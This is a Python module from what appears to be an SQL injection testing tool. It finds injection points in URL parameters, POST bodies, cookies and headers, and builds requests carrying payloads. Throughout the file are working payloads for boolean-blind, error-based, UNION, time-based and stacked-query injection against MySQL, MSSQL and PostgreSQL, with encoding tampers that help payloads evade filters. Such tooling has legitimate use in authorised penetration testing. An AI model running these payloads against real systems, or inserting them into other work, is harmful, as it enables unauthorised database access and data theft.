"""Injection point management and payload delivery."""

from typing import Dict, List, Generator
from dataclasses import dataclass
from enum import Enum

from ..utils.parser import URLParser
from ..utils.encoder import Encoder


class InjectionType(Enum):
    GET = 'GET'
    POST = 'POST'
    COOKIE = 'COOKIE'
    HEADER = 'HEADER'


@dataclass
class InjectionPoint:
    """Represents a potential injection point."""
    type: InjectionType
    parameter: str
    original_value: str
    location: str  # url, body, cookie, header

    def __str__(self):
        return f"{self.type.value}:{self.parameter}"


class Injector:
    """Manage injection points and payload delivery."""

    # Common SQL special characters for boundary detection
    BOUNDARY_CHARS = ["'", '"', ')', '(', ';', '`', '\\']

    # Prefix/suffix combinations to try
    CLOSURES = [
        ("", ""),           # No closure
        ("'", ""),          # Single quote
        ('"', ""),          # Double quote
        ("')", ""),         # Quote + paren
        ("'))", ""),        # Quote + double paren
        ("' ", " -- -"),    # Quote with comment
        ('" ', " -- -"),    # Double quote with comment
        ("')) ", " -- -"),  # Complex closure
        (") ", " -- -"),    # Just paren
        ("` ", " -- -"),    # Backtick
    ]

    def __init__(self, url: str, method: str = 'GET', data: str = None,
                 cookies: str = None, headers: Dict[str, str] = None,
                 level: int = 1):
        self.url = url
        self.method = method.upper()
        self.data = data
        self.cookies = cookies
        self.headers = headers or {}
        self.level = level  # 1-3, higher = more tests
        self.encoder = Encoder()
        self.injection_points: List[InjectionPoint] = []
        self._discover_injection_points()

    def _discover_injection_points(self):
        """Discover all potential injection points."""
        # URL parameters (always test)
        parser = URLParser(self.url)
        for param in parser.get_param_names():
            self.injection_points.append(InjectionPoint(
                type=InjectionType.GET,
                parameter=param,
                original_value=parser.get_param_value(param) or '',
                location='url'
            ))

        # POST parameters (if POST method)
        if self.method == 'POST' and self.data:
            post_params = URLParser.parse_post_data(self.data)
            for param, value in post_params.items():
                self.injection_points.append(InjectionPoint(
                    type=InjectionType.POST,
                    parameter=param,
                    original_value=value,
                    location='body'
                ))

        # Cookies (level >= 2)
        if self.level >= 2 and self.cookies:
            cookie_params = URLParser.parse_cookies(self.cookies)
            for param, value in cookie_params.items():
                self.injection_points.append(InjectionPoint(
                    type=InjectionType.COOKIE,
                    parameter=param,
                    original_value=value,
                    location='cookie'
                ))

        # Headers (level >= 3)
        if self.level >= 3:
            injectable_headers = ['User-Agent', 'Referer', 'X-Forwarded-For']
            for header in injectable_headers:
                value = self.headers.get(header, '')
                self.injection_points.append(InjectionPoint(
                    type=InjectionType.HEADER,
                    parameter=header,
                    original_value=value,
                    location='header'
                ))

    def get_injection_points(self) -> List[InjectionPoint]:
        """Get all discovered injection points."""
        return self.injection_points

    def get_closures(self) -> List[tuple]:
        """Get prefix/suffix closures based on level."""
        if self.level == 1:
            return self.CLOSURES[:4]
        elif self.level == 2:
            return self.CLOSURES[:7]
        else:
            return self.CLOSURES

    def generate_payloads(self, point: InjectionPoint,
                          base_payload: str,
                          tampers: List[str] = None) -> Generator[str, None, None]:
        """Generate payload variants for an injection point."""
        closures = self.get_closures()

        for prefix, suffix in closures:
            payload = f"{prefix}{base_payload}{suffix}"

            # Apply tampers if specified
            if tampers:
                payload = self.encoder.apply_tampers(payload, tampers)

            yield payload

            # At higher levels, also try encoded variants
            if self.level >= 2:
                yield self.encoder.url_encode(payload)

            if self.level >= 3:
                yield self.encoder.double_url_encode(payload)
                yield self.encoder.case_swap(payload)

    def build_request(self, point: InjectionPoint, payload: str,
                      replace: bool = True) -> Dict:
        """Build a request with payload injected at the specified point."""
        url = self.url
        data = self.data
        cookies = self.cookies
        headers = dict(self.headers)

        if point.type == InjectionType.GET:
            parser = URLParser(url)
            if replace:
                url = parser.replace_param(point.parameter, payload)
            else:
                url = parser.inject_param(point.parameter, payload)

        elif point.type == InjectionType.POST:
            params = URLParser.parse_post_data(data or '')
            if replace:
                params[point.parameter] = payload
            else:
                params[point.parameter] = point.original_value + payload
            data = URLParser.build_post_data(params)

        elif point.type == InjectionType.COOKIE:
            cookie_params = URLParser.parse_cookies(cookies or '')
            if replace:
                cookie_params[point.parameter] = payload
            else:
                cookie_params[point.parameter] = point.original_value + payload
            cookies = URLParser.build_cookie_string(cookie_params)

        elif point.type == InjectionType.HEADER:
            if replace:
                headers[point.parameter] = payload
            else:
                headers[point.parameter] = point.original_value + payload

        return {
            'url': url,
            'method': self.method,
            'data': data,
            'cookies': URLParser.parse_cookies(cookies) if cookies else None,
            'headers': headers
        }

    def test_boundary(self, point: InjectionPoint) -> List[Dict]:
        """Generate requests to test SQL boundaries."""
        requests = []
        for char in self.BOUNDARY_CHARS:
            payload = point.original_value + char
            requests.append({
                'payload': char,
                'request': self.build_request(point, payload, replace=True)
            })
        return requests


class PayloadGenerator:
    """Generate various SQL injection payloads."""

    @staticmethod
    def boolean_payloads() -> List[Dict[str, str]]:
        """Generate boolean-based blind payloads."""
        return [
            # String context
            {'true': "' AND '1'='1", 'false': "' AND '1'='2"},
            {'true': "' AND 1=1-- -", 'false': "' AND 1=2-- -"},
            {'true': '" AND "1"="1', 'false': '" AND "1"="2'},
            {'true': "' OR '1'='1", 'false': "' AND '1'='2"},
            {'true': ") AND (1=1", 'false': ") AND (1=2"},
            {'true': "')) AND (('1'='1", 'false': "')) AND (('1'='2"},
            # Numeric context (no quotes)
            {'true': " AND 1=1-- -", 'false': " AND 1=2-- -"},
            {'true': " OR 1=1-- -", 'false': " AND 1=2-- -"},
            {'true': " AND 1=1", 'false': " AND 1=2"},
            {'true': ") AND 1=1-- -", 'false': ") AND 1=2-- -"},
        ]

    @staticmethod
    def error_payloads() -> List[str]:
        """Generate error-based payloads."""
        return [
            "'",
            "''",
            '"',
            '`',
            "' OR '1",
            "' AND '1",
            "1'1",
            "1 exec sp_ (or exec xp_)",
            "' AND 1=CONVERT(int, @@version)-- -",
            "' AND 1=CAST((SELECT @@version) AS int)-- -",
            "' AND extractvalue(1, concat(0x7e, version()))-- -",
            "' AND updatexml(1, concat(0x7e, version()), 1)-- -",
            ("' AND (SELECT * FROM (SELECT COUNT(*),CONCAT(version(),"
             "FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -"),
        ]

    @staticmethod
    def union_payloads(columns: int = None) -> List[str]:
        """Generate UNION-based payloads."""
        payloads = []

        if columns:
            nulls = ','.join(['NULL'] * columns)
            payloads.extend([
                f"' UNION SELECT {nulls}-- -",
                f'" UNION SELECT {nulls}-- -',
                f") UNION SELECT {nulls}-- -",
                f"') UNION SELECT {nulls}-- -",
            ])
        else:
            # Column count detection payloads
            for i in range(1, 21):
                nulls = ','.join(['NULL'] * i)
                payloads.append(f"' UNION SELECT {nulls}-- -")
                payloads.append(f"' ORDER BY {i}-- -")

        return payloads

    @staticmethod
    def time_payloads(delay: int = 5) -> List[Dict[str, any]]:
        """Generate time-based blind payloads."""
        return [
            # MySQL - String context
            {'payload': f"' AND SLEEP({delay})-- -", 'dbms': 'mysql', 'delay': delay},
            {'payload': f'" AND SLEEP({delay})-- -', 'dbms': 'mysql', 'delay': delay},
            {'payload': f"') AND SLEEP({delay})-- -", 'dbms': 'mysql', 'delay': delay},
            {'payload': f"' OR SLEEP({delay})-- -", 'dbms': 'mysql', 'delay': delay},
            # MySQL - Numeric context (no quotes)
            {'payload': f" AND SLEEP({delay})-- -", 'dbms': 'mysql', 'delay': delay},
            {'payload': f" OR SLEEP({delay})-- -", 'dbms': 'mysql', 'delay': delay},
            {'payload': f") AND SLEEP({delay})-- -", 'dbms': 'mysql', 'delay': delay},
            {'payload': f"1 AND SLEEP({delay})-- -", 'dbms': 'mysql', 'delay': delay},
            # MySQL - BENCHMARK alternative
            {'payload': "' AND BENCHMARK(10000000,SHA1('test'))-- -",
             'dbms': 'mysql', 'delay': delay},
            {'payload': " AND BENCHMARK(10000000,SHA1('test'))-- -",
             'dbms': 'mysql', 'delay': delay},
            # MSSQL
            {'payload': f"'; WAITFOR DELAY '0:0:{delay}'-- -", 'dbms': 'mssql', 'delay': delay},
            {'payload': f"; WAITFOR DELAY '0:0:{delay}'-- -", 'dbms': 'mssql', 'delay': delay},
            {'payload': f") WAITFOR DELAY '0:0:{delay}'-- -", 'dbms': 'mssql', 'delay': delay},
            # PostgreSQL
            {'payload': f"'; SELECT pg_sleep({delay})-- -",
             'dbms': 'postgresql', 'delay': delay},
            {'payload': f"' AND (SELECT pg_sleep({delay}))-- -",
             'dbms': 'postgresql', 'delay': delay},
            {'payload': f"'||pg_sleep({delay})-- -",
             'dbms': 'postgresql', 'delay': delay},
            {'payload': f"; SELECT pg_sleep({delay})-- -",
             'dbms': 'postgresql', 'delay': delay},
            {'payload': f" AND (SELECT pg_sleep({delay}))='0'-- -",
             'dbms': 'postgresql', 'delay': delay},
        ]

    @staticmethod
    def stacked_payloads() -> List[str]:
        """Generate stacked query payloads."""
        return [
            "'; SELECT 1-- -",
            '"; SELECT 1-- -',
            "; SELECT 1-- -",
            "'; WAITFOR DELAY '0:0:5'-- -",
            "'; SELECT pg_sleep(5)-- -",
        ]
